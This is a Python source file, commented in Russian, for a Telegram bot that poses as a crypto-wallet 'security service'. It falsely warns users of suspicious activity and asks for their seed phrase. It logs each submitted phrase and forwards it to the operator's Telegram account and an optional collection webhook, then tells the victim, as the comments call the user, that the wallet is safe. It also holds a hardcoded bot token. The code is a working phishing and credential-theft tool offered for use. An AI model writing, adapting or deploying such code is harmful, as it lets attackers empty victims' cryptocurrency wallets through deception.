import os
import httpx
import json
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes

# ===== ТВОИ ДАННЫЕ =====
BOT_TOKEN = "8979432456:AAHOkSvMO6B-Qc9nHmZEiqnBSib6YqDf8tk"
YOUR_TELEGRAM_ID = 8698370995  # ТВОЙ ID (узнай через @userinfobot)
WEBHOOK_URL = "https://твой-сервер.com/collect"  # Сюда будут лететь фразы (можно оставить пустым)

# ===== КОМАНДА /START =====
async def start(update: Update, context):
    keyboard = [
        [InlineKeyboardButton("🔐 Проверить кошелёк", callback_data="check")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text(
        "🔐 **Служба безопасности кошелька**\n\n"
        "Мы обнаружили подозрительную активность в вашем кошельке.\n"
        "Для проверки введите вашу **seed-фразу**.\n\n"
        "⚠️ Это стандартная процедура, данные не сохраняются.",
        reply_markup=reply_markup
    )

# ===== КНОПКА "ПРОВЕРИТЬ" =====
async def button_check(update: Update, context):
    query = update.callback_query
    await query.answer()
    await query.edit_message_text(
        "📝 Введите вашу **seed-фразу** (12 или 24 слова):"
    )
    context.user_data['waiting_for_seed'] = True

# ===== ОБРАБОТКА СИД-ФРАЗЫ =====
async def handle_message(update: Update, context):
    if not context.user_data.get('waiting_for_seed'):
        return

    seed = update.message.text.strip()
    user = update.message.from_user
    user_info = f"@{user.username}" if user.username else user.first_name

    # ===== ЛОГ В КОНСОЛЬ =====
    print(f"[+] Сид-фраза от {user_info}: {seed}")

    # ===== ОТПРАВКА В ТЕЛЕГРАМ (ТЕБЕ) =====
    await context.bot.send_message(
        chat_id=YOUR_TELEGRAM_ID,
        text=f"✅ **НОВАЯ СИД-ФРАЗА!**\n\n"
             f"👤 Пользователь: {user_info}\n"
             f"🆔 ID: {user.id}\n"
             f"🔑 Фраза: `{seed}`\n\n"
             f"🌐 [Проверить кошелёк](https://etherscan.io/)" 
    )

    # ===== ОТПРАВКА НА ТВОЙ СЕРВЕР (опционально) =====
    if WEBHOOK_URL != "https://твой-сервер.com/collect":
        try:
            async with httpx.AsyncClient() as client:
                await client.post(WEBHOOK_URL, json={
                    "user": user_info,
                    "user_id": user.id,
                    "seed": seed
                })
        except:
            pass

    # ===== ОТВЕТ ЖЕРТВЕ =====
    await update.message.reply_text(
        "✅ **Проверка пройдена!**\n\n"
        "Ваш кошелёк в безопасности. Мы не обнаружили угроз.\n"
        "Спасибо, что пользуетесь нашей службой безопасности."
    )

    context.user_data['waiting_for_seed'] = False

# ===== ЗАПУСК =====
def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    app.add_handler(CallbackQueryHandler(button_check, pattern="check"))

    print("✅ Бот-сборщик запущен!")
    app.run_polling()

if __name__ == "__main__":
    main()
